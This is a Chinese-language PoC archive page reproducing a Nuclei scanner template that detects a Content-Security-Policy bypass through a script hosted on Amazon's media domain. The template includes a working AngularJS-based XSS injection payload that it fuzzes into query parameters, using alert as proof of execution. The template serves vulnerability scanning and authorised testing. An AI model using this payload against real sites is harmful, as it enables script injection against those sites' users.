---
title: 'amazon-media-csp-bypass: Content-Security-Policy Bypass - Amazon Media'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Amazon Media
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/amazon-media-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/5zy5ZYO79rCbz4M_5ong0-9keB8IApCfv3pINhZaqju4P9lM-MCg2DKcf6cEf-wa-YBMAeFAj4in-8g-EEbi1oNX7EqPHgHcJeWBnlEVLrxukHQbIvg
references:
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-amazon-media_26663
- https://s4e.io/tools/amazon-media-content-security-policy-bypass-scanner
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
- https://github.com/renniepak/CSPBypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
---

# amazon-media-csp-bypass: Content-Security-Policy Bypass - Amazon Media

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5zy5ZYO79rCbz4M_5ong0-9keB8IApCfv3pINhZaqju4P9lM-MCg2DKcf6cEf-wa-YBMAeFAj4in-8g-EEbi1oNX7EqPHgHcJeWBnlEVLrxukHQbIvg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Amazon Media
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: amazon-media-csp-bypass

info:
  name: Content-Security-Policy Bypass - Amazon Media
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,amazon-media,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "amazon.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: amazon_media_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <body ng-app ng-csp><script src="https://m.media-amazon.com/images/I/81cx8O4at9L.js"></script><input autofocus ng-focus="$event.composedPath()|orderBy:\'[].constructor.from([1],alert)\'"></body>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "amazon_media_csp_xss == true"
# digest: 4b0a00483046022100c60e240de30e6a8cb996bd98724b76d6415854078f64d62c201951bd04107f1e022100dba49f8380e7d99f7bd877204e52076a5dd30860d8ff7351efa073c8da229599:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_amazon-media-csp-bypass-content-security-policy-bypass-amazon-media.yaml`](../../pocs/2025/2025_amazon-media-csp-bypass-content-security-policy-bypass-amazon-media.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/amazon-media-csp-bypass.yaml
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-amazon-media_26663
- https://s4e.io/tools/amazon-media-content-security-policy-bypass-scanner
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
- https://github.com/renniepak/CSPBypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
